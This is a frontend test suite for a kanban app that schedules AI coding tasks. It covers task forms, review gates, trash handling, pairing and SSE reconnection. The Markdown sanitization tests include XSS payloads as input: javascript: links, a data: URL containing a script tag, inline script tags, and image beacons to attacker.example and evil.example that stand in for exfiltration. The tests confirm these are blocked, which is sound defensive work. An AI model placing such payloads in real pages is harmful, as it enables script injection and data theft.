import { afterEach, beforeAll, describe, expect, it, vi } from 'vitest'
import { cleanup, render, screen, waitFor } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { MarkdownView, isSafeMarkdownUrl } from '../src/components/MarkdownView'
import { TaskForm } from '../src/components/TaskForm'
import { TaskDecisionForm } from '../src/components/TaskDecisionForm'
import { TaskDiscussion } from '../src/components/TaskDiscussion'
import { BoardView } from '../src/components/BoardView'
import { TrashView } from '../src/components/TrashView'
import { BrowserSettings } from '../src/BrowserSettings'
import { SupervisorDrawer } from '../src/SupervisorDrawer'
import { App } from '../src/App'
import { forgetBrowserAuthentication } from '../src/api'
import { isSseLive, notifySessionRefreshed, setServerEventsEnabled } from '../src/sse'
import { createDemoBoard, isStackableStatus, type TrashedTask } from '../src/data'
import { clearUiPreferences } from '../src/ui-preferences'

beforeAll(() => {
  if (!HTMLDialogElement.prototype.showModal) {
    HTMLDialogElement.prototype.showModal = function showModal() {
      this.setAttribute('open', '')
    }
  }
  if (!HTMLDialogElement.prototype.close) {
    HTMLDialogElement.prototype.close = function close() {
      this.removeAttribute('open')
    }
  }
})

afterEach(() => {
  cleanup()
  clearUiPreferences()
  vi.restoreAllMocks()
})

describe('MarkdownView 安全 GFM 渲染', () => {
  it('正确渲染 GFM 表格、引用块、删除线、代码块和安全外链，拦截 XSS 链接与原始 HTML', () => {
    expect(isSafeMarkdownUrl('https://example.com/docs')).toBe(true)
    expect(isSafeMarkdownUrl('mailto:dev@example.com')).toBe(true)
    expect(isSafeMarkdownUrl('javascript:alert(1)')).toBe(false)
    expect(isSafeMarkdownUrl('data:text/html,<script>alert(1)</script>')).toBe(false)
    expect(isSafeMarkdownUrl('/api/board')).toBe(false)
    expect(isSafeMarkdownUrl('//evil.example/phish')).toBe(false)

    const md = [
      '### 进度汇总',
      '',
      '> 优先处理阻塞项',
      '',
      '| 任务 | 状态 |',
      '| --- | --- |',
      '| KB-001 | ~~旧状态~~ **待审查** |',
      '',
      '[安全链接](https://example.com) 与 [危险链接](javascript:alert(1)) 与 [相对路径](/api/restart) 与 [协议相对](//evil.example)',
      '',
      '![外泄探针](https://attacker.example/steal?secret=1)',
      '',
      '<script>window.__xss = true</script>',
      '',
      '```ts',
      'const ok = true',
      '```',
    ].join('\n')

    const { container } = render(<MarkdownView content={md} />)
    expect(screen.getByText('进度汇总')).toBeTruthy()
    expect(screen.getByText('优先处理阻塞项')).toBeTruthy()
    expect(container.querySelector('table.supervisor-md-table')).toBeTruthy()
    expect(container.querySelector('del')?.textContent).toBe('旧状态')
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText('[图片：外泄探针]')).toBeTruthy()

    const safeLink = screen.getByRole('link', { name: '安全链接' })
    expect(safeLink.getAttribute('href')).toBe('https://example.com')
    expect(safeLink.getAttribute('rel')).toBe('noopener noreferrer')
    expect(screen.queryByRole('link', { name: '危险链接' })).toBeNull()
    expect(screen.queryByRole('link', { name: '相对路径' })).toBeNull()
    expect(screen.queryByRole('link', { name: '协议相对' })).toBeNull()
    expect(screen.getByText('危险链接')).toBeTruthy()
    expect(container.querySelector('.supervisor-code-lang')?.textContent).toBe('ts')
  })
})

describe('TaskForm 新建任务表单', () => {
  it('校验必填标题、支持添加验收条件并区分保存任务与创建任务', async () => {
    const user = userEvent.setup()
    const demo = createDemoBoard()
    const onSave = vi.fn()
    render(
      <TaskForm
        projects={demo.projects}
        codexModels={[{ id: 'gpt-5', name: 'GPT-5', isDefault: true }]}
        modelsLoading={false}
        modelsError=""
        onRefreshModels={vi.fn()}
        initialStatus="todo"
        onClose={vi.fn()}
        onSave={onSave}
        onAttachmentBusy={vi.fn()}
      />,
    )

    await user.type(screen.getByPlaceholderText(/一句话说清要做什么/), '  实现前端冒烟测试  ')
    await user.click(screen.getByRole('button', { name: /验收清单/ }))
    const checklistInput = screen.getByLabelText('验收条件 1')
    await user.type(checklistInput, '所有核心路径测试通过')

    await user.click(screen.getByRole('button', { name: /保存任务/ }))
    expect(onSave).toHaveBeenCalledTimes(1)
    const [draft, status] = onSave.mock.calls[0]
    expect(status).toBe('saved')
    expect(draft.title).toBe('实现前端冒烟测试')
    expect(draft.checklist).toHaveLength(1)
    expect(draft.checklist[0].text).toBe('所有核心路径测试通过')
  })
})

describe('TaskDecisionForm 审查与验收门禁', () => {
  it('退回必填原因；验收清单未勾完时必须人工勾选确认才能通过', async () => {
    const user = userEvent.setup()
    const demo = createDemoBoard()
    const reviewTask = demo.tasks.find((t) => t.status === 'in_review' && t.checklist.length > 0)!
    const onReject = vi.fn().mockResolvedValue(true)

    const { unmount } = render(
      <TaskDecisionForm
        task={reviewTask}
        decision="review_reject"
        onSubmit={onReject}
        onCancel={vi.fn()}
      />,
    )
    await user.click(screen.getByRole('button', { name: '确认退回' }))
    expect(onReject).not.toHaveBeenCalled()
    expect(screen.getByRole('alert').textContent).toMatch(/请填写退回原因/)

    await user.type(screen.getByPlaceholderText(/说明未通过的原因/), '边界条件未处理')
    await user.click(screen.getByRole('button', { name: '确认退回' }))
    expect(onReject).toHaveBeenCalledWith('边界条件未处理', false)
    unmount()

    const acceptTask = demo.tasks.find((t) => t.status === 'in_acceptance' && t.checklist.some((c) => !c.checked))!
    const onAccept = vi.fn().mockResolvedValue(true)
    render(
      <TaskDecisionForm
        task={acceptTask}
        decision="acceptance_pass"
        onSubmit={onAccept}
        onCancel={vi.fn()}
      />,
    )
    await user.click(screen.getByRole('button', { name: '确认验收通过' }))
    expect(onAccept).not.toHaveBeenCalled()
    expect(screen.getByRole('alert').textContent).toMatch(/验收条件未完成/)

    await user.click(screen.getByLabelText(/我已确认未完成项/))
    await user.click(screen.getByRole('button', { name: '确认验收通过' }))
    expect(onAccept).toHaveBeenCalledWith('', true)
  })
})

describe('BoardView 看板六列与卡片操作', () => {
  it('渲染六个状态队列并支持点击打开详情和一键移入垃圾箱', async () => {
    const user = userEvent.setup()
    const demo = createDemoBoard()
    const onOpenTask = vi.fn()
    const onTrashTask = vi.fn()
    render(
      <BoardView
        filtered={demo.tasks}
        projects={demo.projects}
        codexModels={[]}
        queueStatus={null}
        nowTick={Date.now()}
        dragId={null}
        dropStatus={null}
        hasFilters={false}
        onSetDragId={vi.fn()}
        onSetDropStatus={vi.fn()}
        onSetDropTrash={vi.fn()}
        onMoveTask={vi.fn()}
        onOpenTask={onOpenTask}
        onTrashTask={onTrashTask}
        onQuickAdd={vi.fn()}
        onResetFilters={vi.fn()}
      />,
    )

    for (const label of ['已保存', '待办', '进行中', '待审查', '待验收', '已完成']) {
      expect(screen.getByRole('region', { name: `${label}队列` })).toBeTruthy()
    }
    const target = demo.tasks[0]
    await user.click(screen.getByLabelText(`将 ${target.id} 移入垃圾箱`))
    expect(onTrashTask).toHaveBeenCalledWith(target.id)
    expect(onOpenTask).not.toHaveBeenCalled()

    await user.click(screen.getByRole('button', { name: new RegExp(`查看任务 ${target.id}`) }))
    expect(onOpenTask).toHaveBeenCalledWith(target.id)
  })

  it('非限流队列启用单队列滚动与卡片堆叠并支持一键展开/收起，进行中与待审查队列不启用堆叠', async () => {
    const user = userEvent.setup()
    const demo = createDemoBoard()

    expect(isStackableStatus('saved')).toBe(true)
    expect(isStackableStatus('todo')).toBe(true)
    expect(isStackableStatus('in_acceptance')).toBe(true)
    expect(isStackableStatus('done')).toBe(true)
    expect(isStackableStatus('in_progress')).toBe(false)
    expect(isStackableStatus('in_review')).toBe(false)

    const { rerender } = render(
      <BoardView
        filtered={demo.tasks}
        projects={demo.projects}
        codexModels={[]}
        queueStatus={null}
        nowTick={Date.now()}
        dragId={null}
        dropStatus={null}
        hasFilters={false}
        onSetDragId={vi.fn()}
        onSetDropStatus={vi.fn()}
        onSetDropTrash={vi.fn()}
        onMoveTask={vi.fn()}
        onOpenTask={vi.fn()}
        onTrashTask={vi.fn()}
        onQuickAdd={vi.fn()}
        onResetFilters={vi.fn()}
      />,
    )

    // 已保存、待办、待验收、已完成（均 >= 2 张卡片）启用堆叠与单队列滚动
    for (const label of ['已保存', '待办', '待验收', '已完成']) {
      const col = screen.getByRole('region', { name: `${label}队列` })
      expect(col.classList.contains('is-scrollable-column')).toBe(true)
      expect(col.classList.contains('is-stacked')).toBe(true)
      expect(col.getAttribute('data-stacked')).toBe('true')
      expect(col.querySelectorAll('.task-card.is-stacked-card').length).toBeGreaterThanOrEqual(2)
      expect(screen.getByLabelText(`展开${label}队列卡片`)).toBeTruthy()
    }

    // 进行中与待审查因有数量限制，绝不启用卡片堆叠，也不展示堆叠切换按钮
    for (const label of ['进行中', '待审查']) {
      const col = screen.getByRole('region', { name: `${label}队列` })
      expect(col.classList.contains('is-bounded-column')).toBe(true)
      expect(col.classList.contains('is-stacked')).toBe(false)
      expect(col.getAttribute('data-stacked')).toBe('false')
      expect(col.querySelectorAll('.task-card.is-stacked-card')).toHaveLength(0)
      expect(screen.queryByLabelText(`展开${label}队列卡片`)).toBeNull()
      expect(screen.queryByLabelText(`堆叠${label}队列卡片`)).toBeNull()
    }

    // 点击「待办」队列头部的展开按钮可展开该列全部卡片，再次点击恢复堆叠
    const todoCol = screen.getByRole('region', { name: '待办队列' })
    await user.click(screen.getByLabelText('展开待办队列卡片'))
    expect(todoCol.classList.contains('is-stacked')).toBe(false)
    expect(todoCol.querySelectorAll('.task-card.is-stacked-card')).toHaveLength(0)
    await user.click(screen.getByLabelText('堆叠待办队列卡片'))
    expect(todoCol.classList.contains('is-stacked')).toBe(true)

    // 单张卡片时不折叠，保持完整展示
    const singleSaved = demo.tasks.filter((t) => t.status !== 'saved').concat(demo.tasks.find((t) => t.status === 'saved')!)
    rerender(
      <BoardView
        filtered={singleSaved}
        projects={demo.projects}
        codexModels={[]}
        queueStatus={null}
        nowTick={Date.now()}
        dragId={null}
        dropStatus={null}
        hasFilters={false}
        onSetDragId={vi.fn()}
        onSetDropStatus={vi.fn()}
        onSetDropTrash={vi.fn()}
        onMoveTask={vi.fn()}
        onOpenTask={vi.fn()}
        onTrashTask={vi.fn()}
        onQuickAdd={vi.fn()}
        onResetFilters={vi.fn()}
      />,
    )
    const savedCol = screen.getByRole('region', { name: '已保存队列' })
    expect(savedCol.classList.contains('is-stacked')).toBe(false)
    expect(screen.queryByLabelText('展开已保存队列卡片')).toBeNull()
  })
})

describe('TrashView 垃圾箱筛选、还原、二次确认与孤立附件清理', () => {
  it('支持还原、彻底删除行内二次确认与孤立附件清理入口', async () => {
    const user = userEvent.setup()
    const demo = createDemoBoard()
    const trashed: TrashedTask[] = [
      { ...demo.tasks[0], trashedAt: Date.now() - 60_000 },
      { ...demo.tasks[1], trashedAt: Date.now() - 120_000 },
    ]
    const onRestore = vi.fn()
    const onPurge = vi.fn()
    const onEmpty = vi.fn()

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input)
      if (url.includes('/api/session')) {
        return new Response(JSON.stringify({ csrf: 'test-csrf' }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/uploads/orphans/sweep')) {
        return new Response(JSON.stringify({ removedCount: 2, freedBytes: 2048, remainingOrphans: 0 }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/uploads/orphans')) {
        return new Response(JSON.stringify({ totalOrphans: 2, eligibleCount: 2, eligibleBytes: 2048, protectedCount: 0, graceHours: 24 }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      return new Response('{}', { status: 200, headers: { 'Content-Type': 'application/json' } })
    }))
    localStorage.setItem('kanban-browser-key', 'a'.repeat(64))

    render(
      <TrashView
        tasks={trashed}
        projects={demo.projects}
        codexModels={[]}
        disabled={false}
        onBack={vi.fn()}
        onRestore={onRestore}
        onPurge={onPurge}
        onEmpty={onEmpty}
      />,
    )

    await user.click(screen.getAllByRole('button', { name: /还原任务/ })[0])
    expect(onRestore).toHaveBeenCalledWith(trashed[0].id)

    await user.click(screen.getAllByRole('button', { name: /彻底删除/ })[0])
    expect(onPurge).not.toHaveBeenCalled()
    await user.click(screen.getByRole('button', { name: '确认删除' }))
    expect(onPurge).toHaveBeenCalledWith(trashed[0].id)

    await waitFor(() => expect(screen.getByRole('button', { name: /清理过期孤立附件/ })).toBeTruthy())
    await user.click(screen.getByRole('button', { name: /清理过期孤立附件/ }))
    await user.click(screen.getByRole('button', { name: '确认清理' }))
    await waitFor(() => expect(screen.getByText(/已清理 2 个孤立附件/)).toBeTruthy())
    localStorage.removeItem('kanban-browser-key')
  })

  it('按项目分类展示已删项目与活跃项目的垃圾箱任务，支持项目级还原与永久删除', async () => {
    const user = userEvent.setup()
    const demo = createDemoBoard()
    const activeProjects = demo.projects.filter((p) => p.id !== 'docs')
    const trashedProject = { ...demo.projects.find((p) => p.id === 'docs')!, trashedAt: Date.now() - 10_000 }
    const emptyTrashedProject = { id: 'empty-proj', name: '空项目', path: '', color: '#648bc5', trashedAt: Date.now() - 5_000 }
    const docsTask = demo.tasks.find((t) => t.projectId === 'docs')!
    const kanbanTask = demo.tasks.find((t) => t.projectId === 'kanban')!
    const trashedTasks: TrashedTask[] = [
      { ...docsTask, trashedAt: Date.now() - 10_000 },
      { ...kanbanTask, trashedAt: Date.now() - 30_000 },
    ]
    const onRestoreProject = vi.fn()
    const onPurgeProject = vi.fn()

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input)
      if (url.includes('/api/session')) {
        return new Response(JSON.stringify({ csrf: 'test-csrf' }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/uploads/orphans')) {
        return new Response(JSON.stringify({ totalOrphans: 0, eligibleCount: 0, eligibleBytes: 0, protectedCount: 0, graceHours: 24 }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      return new Response('{}', { status: 200, headers: { 'Content-Type': 'application/json' } })
    }))
    localStorage.setItem('kanban-browser-key', 'a'.repeat(64))

    render(
      <TrashView
        tasks={trashedTasks}
        projects={activeProjects}
        trashedProjects={[trashedProject, emptyTrashedProject]}
        codexModels={[]}
        disabled={false}
        onBack={vi.fn()}
        onRestore={vi.fn()}
        onPurge={vi.fn()}
        onRestoreProject={onRestoreProject}
        onPurgeProject={onPurgeProject}
        onEmpty={vi.fn()}
      />,
    )

    // 三个项目分组均可见（含空项目与活跃项目分组）
    expect(screen.getByRole('region', { name: '项目分组 空项目' })).toBeTruthy()
    expect(screen.getByRole('region', { name: '项目分组 文档站点' })).toBeTruthy()
    expect(screen.getByRole('region', { name: '项目分组 Kanban Web' })).toBeTruthy()

    // 折叠与展开项目分组
    await user.click(screen.getByLabelText('收起项目 文档站点'))
    expect(screen.queryByText(docsTask.title)).toBeNull()
    await user.click(screen.getByLabelText('展开项目 文档站点'))
    expect(screen.getByText(docsTask.title)).toBeTruthy()

    // 还原整个项目
    await user.click(screen.getByRole('button', { name: /还原项目（含 1 项任务）/ }))
    expect(onRestoreProject).toHaveBeenCalledWith('docs')

    // 永久删除空项目（需行内二次确认）
    await user.click(screen.getAllByRole('button', { name: /彻底删除项目/ })[0])
    expect(onPurgeProject).not.toHaveBeenCalled()
    await user.click(screen.getByRole('button', { name: '确认删除' }))
    expect(onPurgeProject).toHaveBeenCalledWith('empty-proj')

    localStorage.removeItem('kanban-browser-key')
  })
})


describe('App 主界面配对解锁与视图切换冒烟', () => {
  it('未配对时自动弹出配对窗口，输入配对码后加载看板并支持切换列表与垃圾箱视图', async () => {
    const user = userEvent.setup()
    forgetBrowserAuthentication()
    const demo = createDemoBoard()
    demo.revision = 1
    let paired = false

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input)
      if (url.includes('/api/session')) {
        if (!paired) {
          return new Response(JSON.stringify({ error: 'pairing', keyStatus: 'available', message: '当前浏览器尚未配对，请输入配对码。' }), {
            status: 401,
            headers: { 'Content-Type': 'application/json' },
          })
        }
        return new Response(JSON.stringify({ csrf: 'smoke-csrf' }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/pairing') && init?.method === 'POST') {
        paired = true
        return new Response(JSON.stringify({ csrf: 'smoke-csrf', browserKey: 'b'.repeat(64) }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        })
      }
      if (url.includes('/api/board')) {
        return new Response(JSON.stringify(demo), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/codex/models')) {
        return new Response(JSON.stringify({ models: [{ id: 'gpt-5', name: 'GPT-5', isDefault: true }] }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/codex/queue')) {
        return new Response(JSON.stringify({ maxConcurrent: 3, cooldownMs: 300_000, inProgressCount: 0, activeRunCount: 0, coolingSlots: [], queuedRuns: [] }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/supervisor')) {
        return new Response(JSON.stringify({ config: { enabled: true, model: 'default', reviewerModel: 'default', autoReviewOnInReview: false, maxReworkCycles: 2, promptShortcuts: [] }, busy: false, unreadCount: 0, messages: [], reviews: [], reworkCounts: {} }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/uploads/orphans')) {
        return new Response(JSON.stringify({ totalOrphans: 0, eligibleCount: 0, eligibleBytes: 0, protectedCount: 0, graceHours: 24 }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      return new Response('{}', { status: 200, headers: { 'Content-Type': 'application/json' } })
    }))

    const { container } = render(<App />)

    const keyInput = await screen.findByLabelText('一次性配对码')
    await user.type(keyInput, 'TEST-1234-ABCD')
    await user.click(screen.getByRole('button', { name: /确认配对/ }))

    await waitFor(() => expect(screen.getByText(demo.tasks[0].title)).toBeTruthy())
    expect(container.querySelector('.app-shell.is-board-view')).toBeTruthy()

    await user.click(screen.getByRole('button', { name: /列表/ }))
    expect(screen.getByRole('table')).toBeTruthy()
    expect(container.querySelector('.app-shell.is-board-view')).toBeNull()

    await user.click(screen.getByRole('button', { name: /打开垃圾箱/ }))
    await waitFor(() => expect(screen.getByText('垃圾箱是空的')).toBeTruthy())
    expect(container.querySelector('.app-shell.is-board-view')).toBeNull()

    forgetBrowserAuthentication()
  })

  it('侧边栏项目移入垃圾箱：进行中任务拦截提示，无进行中任务时确认移入并在垃圾箱按项目分类展示', async () => {
    const user = userEvent.setup()
    forgetBrowserAuthentication()
    localStorage.setItem('kanban-browser-key', 'c'.repeat(64))
    let currentBoard = { ...createDemoBoard(), revision: 1 }
    const trashCalls: string[] = []

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input)
      if (url.includes('/api/session')) {
        return new Response(JSON.stringify({ csrf: 'proj-csrf' }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/projects/docs/trash') && init?.method === 'POST') {
        trashCalls.push('docs')
        const now = Date.now()
        const docsProj = currentBoard.projects.find((p) => p.id === 'docs')!
        const docsTasks = currentBoard.tasks.filter((t) => t.projectId === 'docs')
        currentBoard = {
          ...currentBoard,
          revision: (currentBoard.revision ?? 1) + 1,
          projects: currentBoard.projects.filter((p) => p.id !== 'docs'),
          trashedProjects: [{ ...docsProj, trashedAt: now }],
          tasks: currentBoard.tasks.filter((t) => t.projectId !== 'docs'),
          trashedTasks: docsTasks.map((t) => ({ ...t, trashedAt: now })),
        }
        return new Response(JSON.stringify(currentBoard), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/board')) {
        return new Response(JSON.stringify(currentBoard), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/codex/models')) {
        return new Response(JSON.stringify({ models: [{ id: 'gpt-5', name: 'GPT-5', isDefault: true }] }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/codex/queue')) {
        return new Response(JSON.stringify({ maxConcurrent: 3, cooldownMs: 300_000, inProgressCount: 2, activeRunCount: 0, coolingSlots: [], queuedRuns: [] }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/supervisor')) {
        return new Response(JSON.stringify({ config: { enabled: true, model: 'default', reviewerModel: 'default', autoReviewOnInReview: false, maxReworkCycles: 2, promptShortcuts: [] }, busy: false, unreadCount: 0, messages: [], reviews: [], reworkCounts: {} }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/uploads/orphans')) {
        return new Response(JSON.stringify({ totalOrphans: 0, eligibleCount: 0, eligibleBytes: 0, protectedCount: 0, graceHours: 24 }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      return new Response('{}', { status: 200, headers: { 'Content-Type': 'application/json' } })
    }))

    render(<App />)
    await waitFor(() => expect(screen.getByLabelText('将项目 Kanban Web 移入垃圾箱')).toBeTruthy())

    // Kanban Web 存在进行中任务，点击移入垃圾箱应立即提示拦截
    await user.click(screen.getByLabelText('将项目 Kanban Web 移入垃圾箱'))
    expect(screen.getByRole('alert').textContent).toMatch(/进行中的任务/)
    expect(trashCalls).toHaveLength(0)

    // 文档站点无进行中任务，点击后弹出确认弹窗，确认后级联移入垃圾箱
    await user.click(screen.getByLabelText('将项目 文档站点 移入垃圾箱'))
    expect(screen.getByText('将项目移入垃圾箱')).toBeTruthy()
    await user.click(screen.getByRole('button', { name: /确认移入垃圾箱/ }))
    await waitFor(() => expect(trashCalls).toEqual(['docs']))

    // 打开垃圾箱应按项目分组显示「文档站点」及其下任务
    await user.click(screen.getByRole('button', { name: /打开垃圾箱/ }))
    await waitFor(() => expect(screen.getByRole('region', { name: '项目分组 文档站点' })).toBeTruthy())
    expect(screen.getByText('整理项目快速上手指南')).toBeTruthy()

    forgetBrowserAuthentication()
  })
})

describe('SSE 客户端断连自愈', () => {
  it('EventSource 因 401/503 进入 CLOSED 后，会话刷新时可立即重建连接并恢复 live 状态', () => {
    const instances: Array<{
      readyState: number
      listeners: Record<string, Array<(event: MessageEvent<string>) => void>>
      onerror: (() => void) | null
      closed: boolean
      addEventListener: (type: string, fn: (event: MessageEvent<string>) => void) => void
      close: () => void
    }> = []

    class FakeEventSource {
      static CLOSED = 2
      readyState = 1
      listeners: Record<string, Array<(event: MessageEvent<string>) => void>> = {}
      onerror: (() => void) | null = null
      closed = false
      constructor(_url: string) {
        instances.push(this)
      }
      addEventListener(type: string, fn: (event: MessageEvent<string>) => void) {
        this.listeners[type] = [...(this.listeners[type] ?? []), fn]
      }
      close() {
        this.closed = true
        this.readyState = FakeEventSource.CLOSED
      }
    }

    vi.stubGlobal('EventSource', FakeEventSource)
    try {
      setServerEventsEnabled(true)
      expect(instances).toHaveLength(1)
      instances[0].listeners.ready?.[0]?.({ data: JSON.stringify({ revision: 1 }) } as MessageEvent<string>)
      expect(isSseLive()).toBe(true)

      // 模拟服务端 401/503 导致浏览器永久关闭 EventSource
      instances[0].readyState = FakeEventSource.CLOSED
      instances[0].onerror?.()
      expect(isSseLive()).toBe(false)
      expect(instances[0].closed).toBe(true)

      // 会话 Cookie 恢复后通知 SSE 立即重连
      notifySessionRefreshed()
      expect(instances).toHaveLength(2)
      instances[1].listeners.ready?.[0]?.({ data: JSON.stringify({ revision: 2 }) } as MessageEvent<string>)
      expect(isSseLive()).toBe(true)
    } finally {
      setServerEventsEnabled(false)
    }
  })
})

describe('已配对浏览器重签配对码与一键复制、评论安全 Markdown 与主管冷却设置', () => {
  it('BrowserSettings 支持免重启重新生成配对码、一键复制到剪贴板与隐藏明文', async () => {
    const user = userEvent.setup()
    forgetBrowserAuthentication()
    localStorage.setItem('kanban-browser-key', 'd'.repeat(64))
    const writeText = vi.fn().mockResolvedValue(undefined)
    Object.defineProperty(navigator, 'clipboard', {
      value: { writeText },
      configurable: true,
    })

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input)
      if (url.includes('/api/session')) {
        return new Response(JSON.stringify({ csrf: 'reissue-csrf' }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/browsers/pairing-key') && init?.method === 'POST') {
        return new Response(JSON.stringify({ key: 'ABCD-2345-WXYZ', createdAt: '2026-12-04T09:30:00+08:00' }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        })
      }
      if (url.includes('/api/browsers')) {
        return new Response(JSON.stringify({
          browsers: [{ id: '11111111-1111-4111-8111-111111111111', label: 'Chrome', createdAt: Date.now() - 5000, current: true }],
          keyStatus: 'used',
        }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      return new Response('{}', { status: 200, headers: { 'Content-Type': 'application/json' } })
    }))

    render(<BrowserSettings connected keyStatus="used" onPaired={vi.fn()} onBusyChange={vi.fn()} />)
    await waitFor(() => expect(screen.getByText(/Chrome（当前浏览器）/)).toBeTruthy())

    await user.click(screen.getByRole('button', { name: /重新生成配对码/ }))
    await waitFor(() => expect(screen.getByText('ABCD-2345-WXYZ')).toBeTruthy())

    await user.click(screen.getByRole('button', { name: /一键复制/ }))
    expect(writeText).toHaveBeenCalledWith('ABCD-2345-WXYZ')
    expect(screen.getByRole('button', { name: /已复制/ })).toBeTruthy()

    await user.click(screen.getByRole('button', { name: '隐藏' }))
    expect(screen.queryByText('ABCD-2345-WXYZ')).toBeNull()
    forgetBrowserAuthentication()
  })

  it('TaskDiscussion 评论与审查动态渲染 GFM 表格和代码块，同时拦截 script、javascript: 与外链图片', () => {
    const demo = createDemoBoard()
    const baseTask = demo.tasks[0]
    const task = {
      ...baseTask,
      activity: [
        {
          id: 'ev-status',
          kind: 'status' as const,
          text: '状态变更：待办 → 进行中',
          createdAt: Date.now() - 20_000,
        },
        {
          id: 'ev-comment',
          kind: 'comment' as const,
          text: [
            '| 检查项 | 结论 |',
            '| --- | --- |',
            '| XSS | **已拦截** |',
            '',
            '[安全文档](https://example.com/guide) [恶意脚本](javascript:alert(1))',
            '![追踪像素](https://evil.example/pixel.png)',
            '<script>window.__commentXss = 1</script>',
          ].join('\n'),
          createdAt: Date.now() - 10_000,
        },
      ],
    }

    const { container } = render(<TaskDiscussion task={task} onComment={vi.fn().mockResolvedValue(true)} />)
    expect(container.querySelector('table.supervisor-md-table')).toBeTruthy()
    expect(screen.getByText('已拦截')).toBeTruthy()
    expect(screen.getByRole('link', { name: '安全文档' }).getAttribute('href')).toBe('https://example.com/guide')
    expect(screen.queryByRole('link', { name: '恶意脚本' })).toBeNull()
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText('[图片：追踪像素]')).toBeTruthy()
    expect(screen.getByText('状态变更：待办 → 进行中').tagName).toBe('P')
  })

  it('SupervisorDrawer 设置面板支持将新任务启动间隔、满载冷却与代码审查间隔调整为 0 秒', async () => {
    const user = userEvent.setup()
    forgetBrowserAuthentication()
    localStorage.setItem('kanban-browser-key', 'e'.repeat(64))
    const demo = createDemoBoard()
    const patches: Array<Record<string, unknown>> = []
    let currentState = {
      config: {
        enabled: true,
        model: 'default',
        reviewerModel: 'default',
        autoReviewOnInReview: true,
        maxReworkCycles: 2,
        promptShortcuts: [],
      },
      busy: false,
      unreadCount: 0,
      messages: [],
      reviews: [],
      reworkCounts: {},
    }

    vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input)
      if (url.includes('/api/session')) {
        return new Response(JSON.stringify({ csrf: 'sup-csrf' }), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      if (url.includes('/api/supervisor/config') && init?.method === 'PATCH') {
        const body = JSON.parse(String(init.body ?? '{}')) as Record<string, unknown>
        patches.push(body)
        currentState = {
          ...currentState,
          config: { ...currentState.config, ...body },
        }
        return new Response(JSON.stringify(currentState), { status: 200, headers: { 'Content-Type': 'application/json' } })
      }
      return new Response(JSON.stringify(currentState), { status: 200, headers: { 'Content-Type': 'application/json' } })
    }))

    const onStateChange = vi.fn()
    render(
      <SupervisorDrawer
        open
        state={currentState}
        tasks={demo.tasks}
        projects={demo.projects}
        codexModels={[{ id: 'gpt-5', name: 'GPT-5', isDefault: true }]}
        onClose={vi.fn()}
        onStateChange={onStateChange}
        onRefresh={vi.fn().mockResolvedValue(undefined)}
        onBoardUpdated={vi.fn()}
        onOpenTask={vi.fn()}
        onNotify={vi.fn()}
        onAddPrompt={vi.fn()}
      />,
    )

    await user.click(screen.getByRole('button', { name: '主管设置' }))
    await user.selectOptions(screen.getByLabelText('新任务启动间隔'), '0')
    await user.selectOptions(screen.getByLabelText('满载名额冷却'), '0')
    await user.selectOptions(screen.getByLabelText('代码审查间隔'), '0')

    await waitFor(() => expect(patches).toEqual([
      { executionStartIntervalSeconds: 0 },
      { executionCooldownSeconds: 0 },
      { reviewCooldownSeconds: 0 },
    ]))
    expect(onStateChange).toHaveBeenCalledTimes(3)
    forgetBrowserAuthentication()
  })
})
